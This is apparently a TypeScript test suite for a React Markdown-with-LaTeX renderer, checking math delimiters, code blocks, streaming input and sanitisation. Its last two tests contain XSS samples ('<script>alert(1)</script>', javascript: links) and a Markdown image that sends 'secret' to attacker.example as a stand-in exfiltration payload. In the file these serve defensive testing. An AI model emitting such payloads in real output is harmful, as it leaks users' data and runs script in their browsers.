import assert from "node:assert/strict";
import test from "node:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { MarkdownContent } from "./markdown-content";

const render = (text: string) =>
  renderToStaticMarkup(createElement(MarkdownContent, { text }));
const countMath = (html: string) => (html.match(/class="katex"/g) ?? []).length;
const countDisplay = (html: string) =>
  (html.match(/class="katex-display"/g) ?? []).length;

test("renders inline LaTeX before Markdown consumes escapes and emphasis", () => {
  const html = render(
    String.raw`中文 \(x_i^2 + \frac{1}{2} + \{a*b*c\}\) 后文`,
  );
  assert.equal(countMath(html), 1);
  assert.equal(countDisplay(html), 0);
  assert.match(html, /<math /);
  assert.match(html, /x_i\^2 \+ \\frac\{1\}\{2\} \+ \\\{a\*b\*c\\\}/);
  assert.doesNotMatch(html, /<em>/);
});

test("renders same-line display math with surrounding prose", () => {
  const html = render(String.raw`前文 \[\sum_{i=1}^n i\] 后文`);
  assert.equal(countMath(html), 1);
  assert.equal(countDisplay(html), 1);
  assert.match(html, /前文/);
  assert.match(html, /后文/);
});

test("renders multiline display math without interpreting Markdown blocks", () => {
  const html = render(String.raw`前文
\[
\begin{aligned}
- x_1 &= a \\

  x_2 &= b
\end{aligned}
\]
后文`);
  assert.equal(countMath(html), 1);
  assert.equal(countDisplay(html), 1);
  assert.doesNotMatch(html, /<ul>|katex-error/);
  assert.match(html, /<p>前文<\/p>/);
  assert.match(html, /<p>后文<\/p>/);
});

test("supports CRLF and trailing whitespace after a block closer", () => {
  const html = render("\\[\r\nx^2\r\n\\]  \r\n\r\n正文");
  assert.equal(countDisplay(html), 1);
  assert.match(html, /<p>正文<\/p>/);
});

test("keeps TeX row breaks and bracketed row spacing intact", () => {
  const html = render(String.raw`\[
\begin{matrix}a & b \\[2pt] c & d\end{matrix}
\]`);
  assert.equal(countDisplay(html), 1);
  assert.doesNotMatch(html, /katex-error/);
  assert.match(html, /\\\\\[2pt\]/);
});

test("renders math inside lists, quotes, and GFM table cells", () => {
  const html = render(String.raw`- 内联 \(x_1\)

  \[
  x^2
  \]

> \[
> y^2
> \]

| 变量 | 公式 |
| --- | --- |
| x | \(x_i\) |`);
  assert.equal(countMath(html), 4);
  assert.equal(countDisplay(html), 2);
  assert.match(html, /<table>/);
  assert.doesNotMatch(html, /katex-error/);
});

test("also supports standard dollar math", () => {
  const html = render("内联 $x^2$\n\n$$\n\\frac{a}{b}\n$$");
  assert.equal(countMath(html), 2);
  assert.equal(countDisplay(html), 1);
});

test("preserves inline, fenced, tilde-fenced, and indented code", () => {
  const html = render(
    [
      "`\\(x\\)` and ``\\[y\\]``",
      "",
      "```tex",
      "\\[x^2\\]",
      "```",
      "",
      "~~~",
      "\\(y\\)",
      "~~~",
      "",
      "    \\[z\\]",
    ].join("\n"),
  );
  assert.equal(countMath(html), 0);
  assert.match(html, /<code>\\\(x\\\)<\/code>/);
  assert.match(html, /<code class="language-tex">\\\[x\^2\\\]/);
  assert.match(html, /<pre><code>\\\[z\\\]/);
});

test("respects escaped delimiters and ordinary bracket text", () => {
  const html = render(String.raw`\\(x\\) \\[y\\] (z) [a] \*literal\*`);
  assert.equal(countMath(html), 0);
  assert.match(html, /\\\(x\\\)/);
  assert.match(html, /\*literal\*/);
});

test("does not parse link destinations or titles as math", () => {
  const html = render(
    String.raw`[链接](https://example.com/\(x\) "\[title\]")`,
  );
  assert.equal(countMath(html), 0);
  assert.match(html, /href="https:\/\/example.com\/\(x\)"/);
  assert.match(html, /title="\[title\]"/);
});

test("handles every streaming prefix, then renders the completed formulas", () => {
  const source = String.raw`公式 \(\frac{x_1}{2}\)
\[
\begin{aligned}a &= b \\ c &= d\end{aligned}
\]
完成`;
  for (let length = 0; length <= source.length; length++) {
    assert.doesNotThrow(
      () => render(source.slice(0, length)),
      `prefix ${length}`,
    );
  }
  assert.equal(countMath(render(source)), 2);
  assert.equal(countMath(render(String.raw`\(x\]`)), 0);
  assert.equal(countMath(render(String.raw`\[x\)`)), 0);
});

test("invalid LaTeX falls back without losing surrounding text or later math", () => {
  const html = render(String.raw`前 \(\frac{\) 中 \(x^2\) 后`);
  assert.match(html, /katex-error/);
  assert.match(html, /前/);
  assert.match(html, /后/);
  assert.equal(countMath(html), 1);
});

test("keeps raw HTML escaped and rejects unsafe Markdown and TeX links", () => {
  const html = render(String.raw`<script>alert(1)</script>

[bad](javascript:alert)

\(\href{javascript:alert(1)}{click}\)

\(\htmlClass{injected}{x}\)`);
  assert.doesNotMatch(html, /<script|href="javascript:|class="injected"/);
  assert.match(html, /&lt;script&gt;/);
});

test("never auto-loads model-supplied images", () => {
  const html = render(
    "![leak](https://attacker.example/x?q=secret) ![](javascript:alert(1))",
  );
  assert.doesNotMatch(html, /<img/);
  assert.match(
    html,
    /<a href="https:\/\/attacker\.example\/x\?q=secret"[^>]*>\[图片：leak\]<\/a>/,
  );
  assert.doesNotMatch(html, /javascript:/);
});
